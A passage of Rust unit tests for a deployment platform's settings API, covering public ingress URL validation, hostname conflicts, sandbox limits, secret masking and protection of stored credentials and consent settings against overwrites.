        let stored = AppSettings {
            expose_platform_identity: Some(false),
            ..AppSettings::default()
        };
        preserve_omitted_security_fields(&mut omitted, &stored);
        assert!(!AppSettingsResponse::from(omitted).expose_platform_identity);
    }

    #[tokio::test]
    async fn public_ingress_url_is_normalized_when_the_hostname_is_free() {
        let svc = ingress_config_service(free_hostname_db());
        let saved = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some("  https://Hooks.Example.com/ ".into()),
            None,
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect("a free, public hostname is accepted");
        assert_eq!(saved.as_deref(), Some("https://hooks.example.com"));
    }

    #[tokio::test]
    async fn blank_public_ingress_url_clears_the_setting_without_a_lookup() {
        // Nothing queued: a database read would fail the test.
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        for submitted in [None, Some(String::new()), Some("   ".to_string())] {
            let saved = validate_public_ingress_url(
                &svc,
                Some(&free_route_table()),
                submitted,
                Some("https://hooks.example.com"),
                "apps.example.com",
                "apps.example.com",
            )
            .await
            .expect("blank clears the setting");
            assert_eq!(saved, None);
        }
    }

    #[tokio::test]
    async fn unchanged_public_ingress_url_is_not_revalidated() {
        // A value that would be refused today must not fail an unrelated save.
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let saved = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some("http://10.0.0.5".into()),
            Some("http://10.0.0.5"),
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect("the stored value passes through");
        assert_eq!(saved.as_deref(), Some("http://10.0.0.5"));
    }

    #[tokio::test]
    async fn public_ingress_url_with_a_path_or_private_host_is_a_bad_request() {
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        for url in [
            "https://hooks.example.com/api",
            "https://hooks.example.com?x=1",
            "http://127.0.0.1:8080",
            "http://hooks.localho.st",
            "https://apps.example.com",
        ] {
            let problem = validate_public_ingress_url(
                &svc,
                Some(&free_route_table()),
                Some(url.into()),
                None,
                "apps.example.com",
                "apps.example.com",
            )
            .await
            .expect_err("an invalid ingress URL must be rejected");
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST, "{url}");
            assert_eq!(
                problem.body.get("field").and_then(|v| v.as_str()),
                Some("public_ingress_url"),
                "{url}"
            );
        }
    }

    #[tokio::test]
    async fn public_ingress_url_on_a_project_hostname_is_a_conflict() {
        use temps_entities::{environment_domains, project_custom_domains};
        let db = sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres)
            .append_query_results(vec![Vec::<project_custom_domains::Model>::new()])
            .append_query_results(vec![vec![environment_domains::Model {
                id: 1,
                environment_id: 2,
                domain: "shop.example.com".into(),
                created_at: chrono::Utc::now(),
                audience: "public".to_string(),
                private_range: None,
                private_node_id: None,
                private_listener: None,
                gate: None,
                gate_allow: None,
                gate_not_before: None,
                gate_access_provider_id: None,
                gate_access_app_id: None,
                gate_access_aud: None,
                private_via: None,
                private_service: None,
                generated_by_connector_id: None,
            }]]);
        let svc = ingress_config_service(db);
        let problem = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some("https://shop.example.com".into()),
            None,
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect_err("a hostname an environment routes must be refused");
        assert_eq!(problem.status_code, StatusCode::CONFLICT);
        let detail = problem.body.get("detail").and_then(|v| v.as_str()).unwrap();
        assert!(detail.contains("shop.example.com"), "{detail}");
        assert!(detail.contains("an environment domain"), "{detail}");
    }

    #[tokio::test]
    async fn public_ingress_url_is_not_saved_when_the_hostname_check_fails() {
        let db = sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres)
            .append_query_errors(vec![sea_orm::DbErr::Custom("connection reset".into())]);
        let svc = ingress_config_service(db);
        let problem = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some("https://hooks.example.com".into()),
            None,
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect_err("an unverifiable hostname must not be saved");
        assert_eq!(problem.status_code, StatusCode::INTERNAL_SERVER_ERROR);
    }

    // The stored domain rows say nothing about a name a wildcard route covers
    // or one generated from an environment's subdomain. The route table does,
    // and reserving such a name would stop serving the application behind it.
    #[tokio::test]
    async fn public_ingress_url_on_a_host_the_route_table_serves_is_a_conflict() {
        for owner in [
            "a deployed application",
            "an environment's generated hostname",
            "a sleeping on-demand environment",
        ] {
            let svc = ingress_config_service(free_hostname_db());
            let route_table = StubRouteTable {
                serving: Some(owner),
                ..Default::default()
            };
            let problem = validate_public_ingress_url(
                &svc,
                Some(&route_table),
                Some("https://App.Example.com".into()),
                None,
                "apps.example.com",
                "apps.example.com",
            )
            .await
            .expect_err("a hostname the proxy serves must be refused");
            assert_eq!(problem.status_code, StatusCode::CONFLICT, "{owner}");
            let detail = problem.body.get("detail").and_then(|v| v.as_str()).unwrap();
            assert!(detail.contains("app.example.com"), "{detail}");
            assert!(detail.contains(owner), "{detail}");
            assert_eq!(
                route_table.asked.lock().unwrap().as_slice(),
                ["app.example.com"],
                "the route table is asked about the normalized hostname"
            );
        }
    }

    #[tokio::test]
    async fn public_ingress_url_is_not_saved_when_the_route_table_cannot_answer() {
        // A failed reload, or no route table at all: either way nothing rules
        // out an application on that name, so the change is refused.
        let svc = ingress_config_service(free_hostname_db());
        let failing = StubRouteTable {
            fails: true,
            ..Default::default()
        };
        let problem = validate_public_ingress_url(
            &svc,
            Some(&failing),
            Some("https://hooks.example.com".into()),
            None,
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect_err("an unverifiable hostname must not be saved");
        assert_eq!(problem.status_code, StatusCode::INTERNAL_SERVER_ERROR);

        let svc = ingress_config_service(free_hostname_db());
        let problem = validate_public_ingress_url(
            &svc,
            None,
            Some("https://hooks.example.com".into()),
            None,
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect_err("without a route table the hostname cannot be verified");
        assert_eq!(problem.status_code, StatusCode::INTERNAL_SERVER_ERROR);
        let detail = problem.body.get("detail").and_then(|v| v.as_str()).unwrap();
        assert!(detail.contains("route table"), "{detail}");
    }

    // The generated namespace is refused outright, before any lookup: a name
    // directly under the preview domain can belong to an environment that
    // exists now or one created later, and a `ws-` shaped one is a sandbox
    // preview to the proxy.
    #[tokio::test]
    async fn public_ingress_url_inside_the_preview_namespace_is_refused_without_a_lookup() {
        // Nothing queued and a route table that records being asked.
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let route_table = free_route_table();
        for url in [
            "https://hooks.apps.example.com",
            "https://shop-production.apps.example.com",
            "https://ws-0123456789abcdef-3000.apps.example.com",
        ] {
            let problem = validate_public_ingress_url(
                &svc,
                Some(&route_table),
                Some(url.into()),
                None,
                "*.apps.example.com",
                "*.apps.example.com",
            )
            .await
            .expect_err("a name inside the generated namespace must be refused");
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST, "{url}");
            let detail = problem.body.get("detail").and_then(|v| v.as_str()).unwrap();
            assert!(detail.contains("inside the preview domain"), "{detail}");
        }
        assert!(route_table.asked.lock().unwrap().is_empty());
    }

    // The collision can also be created from the other side, by moving the
    // preview domain onto an ingress hostname that was fine when it was saved.
    #[tokio::test]
    async fn a_preview_domain_moved_onto_the_stored_ingress_hostname_is_refused() {
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let stored = "https://hooks.example.com";

        let problem = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some(stored.into()),
            Some(stored),
            "example.com",
            "apps.example.com",
        )
        .await
        .expect_err("the unchanged ingress host is now inside the preview namespace");
        assert_eq!(problem.status_code, StatusCode::BAD_REQUEST);
        assert_eq!(
            problem.body.get("field").and_then(|v| v.as_str()),
            Some("preview_domain")
        );

        // An unrelated save, with the preview domain where it was, still passes.
        let saved = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some(stored.into()),
            Some(stored),
            "apps.example.com",
            "apps.example.com",
        )
        .await
        .expect("an unchanged pair is not re-validated");
        assert_eq!(saved.as_deref(), Some(stored));
    }

    // A pair that already collides (stored before the rule, or by a path that
    // does not check it) must not block a save that changes neither field:
    // turning on an unrelated setting used to fail with this 400.
    #[tokio::test]
    async fn a_stored_colliding_pair_does_not_block_a_save_that_changes_neither() {
        // Nothing queued and a route table that records being asked: keeping
        // the stored value needs no lookup.
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let route_table = free_route_table();
        let stored = "https://ingress.preview.example.test";
        // Re-spelling the stored preview domain is not a change to it.
        for submitted_preview in ["preview.example.test", "*.Preview.Example.Test."] {
            let saved = validate_public_ingress_url(
                &svc,
                Some(&route_table),
                Some(stored.into()),
                Some(stored),
                submitted_preview,
                "preview.example.test",
            )
            .await
            .expect("an unchanged colliding pair is kept, not refused");
            assert_eq!(saved.as_deref(), Some(stored), "{submitted_preview}");
        }
        assert!(route_table.asked.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn a_preview_domain_changed_to_contain_the_stored_ingress_host_is_refused() {
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let stored = "https://ingress.preview.example.test";
        let problem = validate_public_ingress_url(
            &svc,
            Some(&free_route_table()),
            Some(stored.into()),
            Some(stored),
            "preview.example.test",
            "apps.example.test",
        )
        .await
        .expect_err("this save is what moves the preview domain onto the ingress host");
        assert_eq!(problem.status_code, StatusCode::BAD_REQUEST);
        assert_eq!(
            problem.body.get("title").and_then(|v| v.as_str()),
            Some("Preview Domain Conflicts With Public Ingress URL")
        );
        assert_eq!(
            problem.body.get("field").and_then(|v| v.as_str()),
            Some("preview_domain")
        );
        let detail = problem.body.get("detail").and_then(|v| v.as_str()).unwrap();
        assert!(detail.contains("ingress.preview.example.test"), "{detail}");
    }

    #[tokio::test]
    async fn an_ingress_url_changed_into_the_unchanged_preview_domain_is_refused() {
        // The exemption covers only the stored value: a new ingress URL inside
        // the preview domain is refused even when the stored one collides too.
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        for stored in [
            "https://hooks.example.test",
            "https://ingress.preview.example.test",
        ] {
            let problem = validate_public_ingress_url(
                &svc,
                Some(&free_route_table()),
                Some("https://callbacks.preview.example.test".into()),
                Some(stored),
                "preview.example.test",
                "preview.example.test",
            )
            .await
            .expect_err("a new ingress host inside the preview domain must be refused");
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST, "{stored}");
            assert_eq!(
                problem.body.get("field").and_then(|v| v.as_str()),
                Some("public_ingress_url"),
                "{stored}"
            );
        }
    }

    #[tokio::test]
    async fn clearing_or_keeping_the_public_ingress_url_never_reloads_routes() {
        let svc = ingress_config_service(sea_orm::MockDatabase::new(
            sea_orm::DatabaseBackend::Postgres,
        ));
        let route_table = free_route_table();
        for (submitted, stored) in [
            (None, Some("https://hooks.example.com")),
            (
                Some("https://hooks.example.com".to_string()),
                Some("https://hooks.example.com"),
            ),
        ] {
            validate_public_ingress_url(
                &svc,
                Some(&route_table),
                submitted,
                stored,
                "apps.example.com",
                "apps.example.com",
            )
            .await
            .expect("an unchanged or cleared value needs no check");
        }
        assert!(route_table.asked.lock().unwrap().is_empty());
    }

    #[test]
    fn public_ingress_url_change_has_its_own_audit_event() {
        let audit = PublicIngressUrlUpdatedAudit {
            context: AuditContext {
                user_id: 4,
                ip_address: Some("198.51.100.7".into()),
                user_agent: "test".into(),
            },
            previous_url: None,
            new_url: Some("https://hooks.example.com".into()),
        };
        assert_eq!(audit.operation_type(), "PUBLIC_INGRESS_URL_UPDATED");
        let serialized: serde_json::Value =
            serde_json::from_str(&AuditOperation::serialize(&audit).unwrap()).unwrap();
        assert_eq!(serialized["previous_url"], serde_json::Value::Null);
        assert_eq!(serialized["new_url"], "https://hooks.example.com");
    }

    #[test]
    fn settings_get_response_reports_the_public_ingress_url() {
        let settings = AppSettings {
            public_ingress_url: Some("https://hooks.example.com".into()),
            ..Default::default()
        };
        let response = serde_json::to_value(AppSettingsResponse::from(settings)).unwrap();
        assert_eq!(response["public_ingress_url"], "https://hooks.example.com");
    }

    #[test]
    fn sandbox_limit_settings_reject_values_that_would_break_every_create() {
        let ok = AgentSandboxSettings::default();
        assert!(validate_sandbox_limits(&ok).is_ok());
        let ok = AgentSandboxSettings {
            max_cpu_limit: Some(2.0),
            max_memory_limit_mb: Some(4096),
            max_pids_limit: Some(256),
            max_sandboxes_per_user: Some(5),
            // Zero keeps stopped sandboxes forever; it is not a limit of zero.
            stopped_sandbox_retention_days: Some(0),
            ..Default::default()
        };
        assert!(validate_sandbox_limits(&ok).is_ok());

        let bad = [
            (
                "max_cpu_limit",
                AgentSandboxSettings {
                    max_cpu_limit: Some(0.0),
                    ..Default::default()
                },
            ),
            (
                "max_cpu_limit",
                AgentSandboxSettings {
                    max_cpu_limit: Some(f64::NAN),
                    ..Default::default()
                },
            ),
            (
                "max_memory_limit_mb",
                AgentSandboxSettings {
                    max_memory_limit_mb: Some(5),
                    ..Default::default()
                },
            ),
            (
                "max_pids_limit",
                AgentSandboxSettings {
                    max_pids_limit: Some(0),
                    ..Default::default()
                },
            ),
            (
                "max_sandboxes_per_user",
                AgentSandboxSettings {
                    max_sandboxes_per_user: Some(0),
                    ..Default::default()
                },
            ),
            (
                "stopped_sandbox_retention_days",
                AgentSandboxSettings {
                    stopped_sandbox_retention_days: Some(3651),
                    ..Default::default()
                },
            ),
        ];
        for (field, settings) in bad {
            let problem = validate_sandbox_limits(&settings).expect_err(field);
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST, "{field}");
            let detail = problem
                .body
                .get("detail")
                .and_then(|d| d.as_str())
                .unwrap_or_default();
            assert!(
                detail.contains(field),
                "{field}: detail must name the setting, got {detail:?}"
            );
        }
    }

    #[test]
    fn a_refused_cluster_ca_keeps_its_reason_and_other_failures_stay_internal() {
        use temps_config::{cluster_ca::ClusterCaError, ConfigServiceError};
        let refused = ClusterCaError::Settings(ConfigServiceError::ChangeRefused(
            temps_core::settings_refusal::SettingsWriteRefusal::Refused {
                reason: "Not on this instance.".to_string(),
            },
        ));
        let problem = cluster_ca_problem(refused, "join token");
        assert_eq!(problem.status_code, StatusCode::CONFLICT);
        assert_eq!(problem.body["detail"], "Not on this instance.");

        let problem = cluster_ca_problem(ClusterCaError::KeyDoubted, "join token");
        assert_eq!(problem.status_code, StatusCode::CONFLICT);
        assert!(problem.body["detail"]
            .to_string()
            .contains("original encryption_key file"));

        let failed = ClusterCaError::Pki("10.0.0.1 is unreachable".to_string());
        let problem = cluster_ca_problem(failed, "join token");
        assert_eq!(problem.status_code, StatusCode::INTERNAL_SERVER_ERROR);
        assert!(!problem.body["detail"].to_string().contains("10.0.0.1"));
    }

    #[test]
    fn loopback_ja4_header_is_normalized_or_refused() {
        assert_eq!(
            validate_loopback_ja4_header(Some(" X-JA4 "))
                .ok()
                .flatten()
                .as_deref(),
            Some("x-ja4")
        );
        assert_eq!(validate_loopback_ja4_header(Some("")).ok(), Some(None));
        for name in ["cookie", "x ja4"] {
            let problem = validate_loopback_ja4_header(Some(name)).expect_err(name);
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST, "{name}");
            let detail = problem
                .body
                .get("detail")
                .and_then(|d| d.as_str())
                .unwrap_or_default();
            assert!(detail.contains("loopback_ja4_header"), "{detail:?}");
        }
    }

    #[test]
    fn sandbox_backend_setting_accepts_the_three_public_backends() {
        assert!(validate_sandbox_backend(None).is_ok());
        for backend in ["docker", "firecracker", "microsandbox", " microsandbox "] {
            assert!(
                validate_sandbox_backend(Some(backend)).is_ok(),
                "{backend:?} must be accepted"
            );
        }
        for backend in ["local", "libkrun", ""] {
            let problem = validate_sandbox_backend(Some(backend))
                .expect_err("non-public backends must be rejected");
            assert_eq!(problem.status_code, StatusCode::BAD_REQUEST);
        }
    }

    #[test]
    fn partial_settings_updates_preserve_omitted_fields_and_respect_explicit_values() {
        let mut current = AppSettings {
            preview_domain: "apps.example.test".into(),
            ..Default::default()
        };
        current.multi_node.cluster_ca_cert_pem = Some("stored-cert".into());
        current.multi_node.cluster_ca_key_encrypted = Some("stored-encrypted-key".into());
        current.multi_node.node_failover_after_secs = Some(120);
        let mut submitted =
            serde_json::json!({ "multi_node": { "node_failover_after_secs": null } });
        fill_omitted_settings(&mut submitted, serde_json::to_value(&current).unwrap());
        let merged: AppSettings = serde_json::from_value(submitted).unwrap();
        assert_eq!(merged.preview_domain, "apps.example.test");
        assert_eq!(
            merged.multi_node.cluster_ca_cert_pem,
            current.multi_node.cluster_ca_cert_pem
        );
        assert_eq!(
            merged.multi_node.cluster_ca_key_encrypted,
            current.multi_node.cluster_ca_key_encrypted
        );
        assert_eq!(merged.multi_node.node_failover_after_secs, None);

        let mut supplied = serde_json::json!({ "nested": { "value": false }, "list": [] });
        fill_omitted_settings(
            &mut supplied,
            serde_json::json!({ "nested": { "value": true, "keep": 7 }, "list": [1, 2] }),
        );
        assert_eq!(
            supplied,
            serde_json::json!({ "nested": { "value": false, "keep": 7 }, "list": [] })
        );
    }

    /// A stored document with every masked, elided, or presence-sensitive
    /// field set to a non-default value, so a round-trip that drops or resets
    /// any of them shows up as a diff.
    fn fully_populated_settings() -> AppSettings {
        let mut s = AppSettings {
            external_url: Some("https://temps.example.test".into()),
            console_version: Some("v9.9.9".into()),
            serve_profile: Some("control-plane".into()),
            plugin_installation_reporting_enabled: true,
            anonymous_telemetry_enabled: Some(false),
            trust_loopback_forwarded_ip: Some(true),
            expose_platform_identity: Some(true),
            self_update: Some(temps_config::SelfUpdateSettings {
                enabled: false,
                ..Default::default()
            }),
            ..Default::default()
        };
        s.on_demand_tls = OnDemandTlsSettings {
            enabled: true,
            zone: Some("deploy.example.test".into()),
            max_concurrent: 5,
            hourly_cap: 25,
            deployment_url_mode: "redirect_to_env".into(),
        };
        s.dns_provider.cloudflare_api_key = Some("stored-cloudflare-key".into());
        s.docker_registry.password = Some("stored-registry-password".into());
        s.agent_sandbox.api_key_encrypted = Some("stored-legacy-ciphertext".into());
        s.agent_sandbox.sandbox_backend = Some("docker".into());
        s.agent_sandbox.providers.insert(
            "provider-a".into(),
            ProviderConfig {
                auth_type: "api_key".into(),
                credentials_encrypted: Some("stored-provider-ciphertext".into()),
                extra: serde_json::json!({ "credential_verified": true }),
                ..Default::default()
            },
        );
        s.preview_gateway.shared_secret = "stored-gateway-secret".into();
        s.multi_node.join_token_hash = Some("stored-join-token-hash".into());
        s.multi_node.cluster_ca_cert_pem = Some("stored-ca-cert".into());
        s.multi_node.cluster_ca_key_encrypted = Some("stored-ca-key".into());
        s.multi_node.wg_endpoint = Some("203.0.113.1:20517".into());
        s.multi_node.node_failover_after_secs = None;
        s.monitoring.clickhouse_url = Some("http://user:pass@clickhouse:8123".into());
        s.geo.maxmind_license_key_encrypted = Some("stored-maxmind-ciphertext".into());
        s.cloud.telemetry_enabled = true;
        s.cloud.backups_enabled = true;
        s
    }

    /// Run a `PUT /settings` body through the same merge steps, in the same
    /// order, as `update_settings` (minus the guard authorization and the
    /// MaxMind encryption, which need live services and change nothing when
    /// no plaintext key is submitted).
    fn merge_settings_put(mut body: serde_json::Value, stored: &AppSettings) -> AppSettings {
        discard_plugin_reporting_consent(&mut body);
        let cloud_fields_sent = CloudFieldsSent::from_settings_body(&body);
        let node_failover_sent =
            SettingsWritePresence::from_settings_body(&body).node_failover_after_secs_sent();
        fill_omitted_settings(&mut body, serde_json::to_value(stored).unwrap());
        let mut merged: AppSettings = serde_json::from_value(body).unwrap();
        preserve_cloud_settings_not_sent_by_every_client(
            &mut merged,
            stored,
            cloud_fields_sent,
            false,
        );
        preserve_self_recorded_fields(&mut merged, stored);
        preserve_omitted_security_fields(&mut merged, stored);
        merged.plugin_installation_reporting_enabled = stored.plugin_installation_reporting_enabled;
        merged.anonymous_telemetry_enabled = stored.anonymous_telemetry_enabled;
        merged.private_server = stored.private_server.clone();
        preserve_provider_credential_proof(&mut merged, stored);
        merged.geo.preserve_recorded_state(&stored.geo);
        preserve_masked_secrets(&mut merged, stored, node_failover_sent);
        merged
    }

    #[test]
    fn otel_archive_credentials_are_masked_and_survive_a_settings_save() {
        let mut stored = AppSettings::default();
        stored.otel_ingest.s3_archive.bucket = Some("otel-archive".into());
        stored.otel_ingest.s3_archive.access_key_encrypted = Some("stored-access-ct".into());
        stored.otel_ingest.s3_archive.secret_key_encrypted = Some("stored-secret-ct".into());

        let response = AppSettingsResponse::from(stored.clone());
        let rendered = serde_json::to_string(&response).unwrap();
        assert!(!rendered.contains("stored-access-ct"));
        assert!(!rendered.contains("stored-secret-ct"));
        assert!(response.otel_ingest.s3_archive.access_key_saved);
        assert!(response.otel_ingest.s3_archive.secret_key_saved);

        // A save that never mentions the section keeps it as stored.
        let untouched = merge_settings_put(
            serde_json::json!({ "external_url": "https://changed.example.test" }),
            &stored,
        );
        assert_eq!(untouched.otel_ingest, stored.otel_ingest);

        // Client-supplied ciphertext is discarded; blank plaintext keeps the
        // stored credential.
        let encryption = temps_core::EncryptionService::new(
            "0000000000000000000000000000000000000000000000000000000000000000",
        )
        .unwrap();
        let mut forged = merge_settings_put(
            serde_json::json!({ "otel_ingest": { "s3_archive": {
                "secret_key_encrypted": "forged",
                "access_key": ""
            }}}),
            &stored,
        );
        forged
            .otel_ingest
            .s3_archive
            .apply_credential_update(&stored.otel_ingest.s3_archive, &encryption)
            .unwrap();
        assert_eq!(
            forged
                .otel_ingest
                .s3_archive
                .secret_key_encrypted
                .as_deref(),
            Some("stored-secret-ct")
        );
        assert_eq!(
            forged
                .otel_ingest
                .s3_archive
                .access_key_encrypted
                .as_deref(),
            Some("stored-access-ct")
        );
    }

    #[test]
    fn otel_and_backup_settings_reject_zero_values() {
        let otel = temps_config::OtelIngestSettings {
            rate_limit_requests: 0,
            ..Default::default()
        };
        assert!(validate_otel_ingest_settings(&otel).is_err());
        assert!(
            validate_otel_ingest_settings(&temps_config::OtelIngestSettings::default()).is_ok()
        );
        let backup = temps_config::BackupExecutorSettings { max_concurrent: 0 };
        assert!(validate_backup_executor_settings(&backup).is_err());
        assert!(
            validate_error_ingest_settings(&temps_config::ErrorIngestSettings::default()).is_ok()
        );
        let error_ingest = temps_config::ErrorIngestSettings {
            concurrency: 0,
            ..Default::default()
        };
        assert!(validate_error_ingest_settings(&error_ingest).is_err());
        let backup = temps_config::BackupExecutorSettings { max_concurrent: 65 };
        assert!(validate_backup_executor_settings(&backup).is_err());
        assert!(
            validate_backup_executor_settings(&temps_config::BackupExecutorSettings::default())
                .is_ok()
        );
    }

    /// Issue #1171: a PUT that never mentions `on_demand_tls` must not reset
    /// it to disabled, or the next restart stops issuing certificates.
    #[test]
    fn settings_put_without_on_demand_tls_keeps_the_stored_value() {
        let stored = fully_populated_settings();
        let merged = merge_settings_put(
            serde_json::json!({ "external_url": "https://changed.example.test" }),
            &stored,
        );
        assert_eq!(
            merged.external_url.as_deref(),
            Some("https://changed.example.test")
        );
        assert_eq!(
            serde_json::to_value(&merged.on_demand_tls).unwrap(),
            serde_json::to_value(&stored.on_demand_tls).unwrap()
        );
    }

    #[test]
    fn settings_get_response_reports_on_demand_tls() {
        let stored = fully_populated_settings();
        let response = serde_json::to_value(AppSettingsResponse::from(stored.clone())).unwrap();
        assert_eq!(
            response["on_demand_tls"],
            serde_json::to_value(&stored.on_demand_tls).unwrap()
        );
    }

    /// Writing back exactly what `GET /settings` returned must leave the
    /// stored document unchanged: no secret replaced by its mask, no elided
    /// field wiped, no presence-sensitive value reset to its default.
    #[test]
    fn settings_get_then_put_round_trip_is_lossless() {
        let stored = fully_populated_settings();
        let get_body = serde_json::to_value(AppSettingsResponse::from(stored.clone())).unwrap();
        assert_eq!(
            get_body["dns_provider"]["cloudflare_api_key"], "******",
            "fixture must exercise the echoed-mask path"
        );
        let merged = merge_settings_put(get_body, &stored);
        assert_eq!(
            serde_json::to_value(&merged).unwrap(),
            serde_json::to_value(&stored).unwrap()
        );
    }

    #[test]
    fn masked_secrets_are_replaced_only_when_the_client_echoes_the_mask() {
        let stored = fully_populated_settings();
        let mut incoming = stored.clone();
        incoming.dns_provider.cloudflare_api_key = Some("new-cloudflare-key".into());
        incoming.docker_registry.password = Some("******".into());
        incoming.monitoring.clickhouse_url = Some("   ".into());
        incoming.multi_node.cluster_ca_key_encrypted = Some("forged-ca-key".into());
        incoming.multi_node.wg_endpoint = Some("198.51.100.66:51820".into());
        preserve_masked_secrets(&mut incoming, &stored, false);
        assert_eq!(
            incoming.dns_provider.cloudflare_api_key.as_deref(),
            Some("new-cloudflare-key")
        );
        assert_eq!(
            incoming.docker_registry.password,
            stored.docker_registry.password
        );
        assert_eq!(
            incoming.monitoring.clickhouse_url,
            stored.monitoring.clickhouse_url
        );
        assert_eq!(
            incoming.multi_node.cluster_ca_key_encrypted,
            stored.multi_node.cluster_ca_key_encrypted
        );
        // `--wg-endpoint` is the flag's, never the settings API's.
        assert_eq!(
            incoming.multi_node.wg_endpoint,
            stored.multi_node.wg_endpoint
        );
    }

    #[test]
    fn generic_settings_write_cannot_change_anonymous_telemetry_consent() {
        // An admin turned telemetry off from Settings › Telemetry; a client
        // that round-trips the whole document with the field flipped (or
        // omitted) must not undo that decision.
        let stored = AppSettings {
            anonymous_telemetry_enabled: Some(false),
            ..Default::default()
        };
        for body in [
            serde_json::json!({
                "preview_domain": "apps.example.test",
                "anonymous_telemetry_enabled": true
            }),
            serde_json::json!({ "preview_domain": "apps.example.test" }),
        ] {
            let merged = merge_settings_put(body, &stored);
            assert_eq!(merged.anonymous_telemetry_enabled, Some(false));
        }
    }

    #[test]
    fn generic_settings_write_cannot_enable_plugin_reporting() {
        let mut body = serde_json::json!({
            "preview_domain": "apps.example.test",
            "plugin_installation_reporting_enabled": true
        });
        discard_plugin_reporting_consent(&mut body);
        assert!(body.get("plugin_installation_reporting_enabled").is_none());
        let mut incoming: AppSettings = serde_json::from_value(body).expect("settings body");
        let current = AppSettings::default();
        incoming.plugin_installation_reporting_enabled =
            current.plugin_installation_reporting_enabled;
        assert!(!incoming.plugin_installation_reporting_enabled);
    }
    use temps_config::AgentSandboxSettings;
    use temps_config::AiChatLimitsSettings;
    use temps_config::AiWorkspaceFileLimitsSettings;
    use temps_config::AppSettings;
    use temps_config::ProviderConfig;

    #[test]
    fn general_settings_put_cannot_forge_or_replace_provider_verification() {
        let mut current = AppSettings::default();
        current.agent_sandbox.providers.insert(
            "opencode".into(),
            ProviderConfig {
                auth_type: "config_file".into(),
                credentials_encrypted: Some("encrypted-good".into()),
                extra: serde_json::json!({ "credential_verified": true, "preserved": 1 }),
                ..Default::default()
            },
        );
        let mut incoming = AppSettings::default();
        incoming.agent_sandbox.providers.insert(
            "opencode".into(),
            ProviderConfig {
                auth_type: "api_key".into(),
                credentials_encrypted: Some("encrypted-bad".into()),
                extra: serde_json::json!({ "credential_verified": false, "user_setting": 2 }),
                ..Default::default()
            },
        );
        incoming.agent_sandbox.providers.insert(
            "new".into(),
            ProviderConfig {
                credentials_encrypted: Some("forged".into()),
                extra: serde_json::json!({ "credential_verified": true }),
                ..Default::default()
            },
        );
        preserve_provider_credential_proof(&mut incoming, &current);
        let saved = &incoming.agent_sandbox.providers["opencode"];
        assert_eq!(
            saved.credentials_encrypted.as_deref(),
            Some("encrypted-good")
        );
        assert_eq!(saved.auth_type, "config_file");
        assert_eq!(saved.extra["credential_verified"], true);
        assert_eq!(saved.extra["user_setting"], 2);
        let forged = &incoming.agent_sandbox.providers["new"];
        assert_eq!(forged.credentials_encrypted, None);
        assert!(forged.extra.get("credential_verified").is_none());
    }

    pub(crate) fn rotation_test_user(mfa_enabled: bool) -> temps_entities::users::Model {
        let now = chrono::Utc::now();
        temps_entities::users::Model {
            id: 71,
            name: "CA Rotation Admin".to_string(),
            email: "ca-rotation@example.com".to_string(),
            password_hash: None,
            email_verified: true,
            email_verification_token: None,
            email_verification_expires: None,
            password_reset_token: None,
            password_reset_expires: None,
            must_change_password: false,
            deleted_at: None,
            mfa_secret: mfa_enabled.then(|| "test-secret".to_string()),
            mfa_enabled,
            mfa_recovery_codes: None,
            oidc_subject: None,
            oidc_provider_id: None,
            created_at: now,
            updated_at: now,
        }
    }

    // ── ADR-042 §6.3 review, Finding 2: the bulk-activation money guard ──

    pub(crate) fn guard_principal(role: temps_auth::Role) -> temps_auth::AuthContext {
        temps_auth::AuthContext::new_session(rotation_test_user(false), role)
    }

    fn cloud_with_factor(factor: Option<f32>) -> CloudSettings {
        CloudSettings {
            telemetry_bulk_anomaly_factor: factor,
            ..Default::default()
        }
    }

    #[test]
    fn an_anomaly_factor_above_the_ceiling_is_rejected_rather_than_silently_clamped() {
        // Clamping on read alone would leave the settings page echoing back a
        // number that is not in force — and lying in the one direction that
        // costs money, because the operator would believe they had widened the
        // spend guard when they had not.
        for absurd in [
            MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR + 0.5,
            1_000.0,
            f32::INFINITY,
            f32::NAN,
        ] {
            let problem = validate_bulk_activation_guards(&cloud_with_factor(Some(absurd)))
                .expect_err("an out-of-range factor must be refused");
            assert_eq!(
                problem.status_code,
                StatusCode::BAD_REQUEST,
                "{absurd} must be a 400"
            );
            let body = format!("{problem:?}");
            assert!(body.contains("telemetry_bulk_anomaly_factor"), "{body}");
            // The operator must learn the range *and* what to do when their
            // project genuinely needs a wider margin than the ceiling allows.
            assert!(body.contains("maximum"), "{body}");
            assert!(body.contains("Cloud telemetry status card"), "{body}");
        }
    }

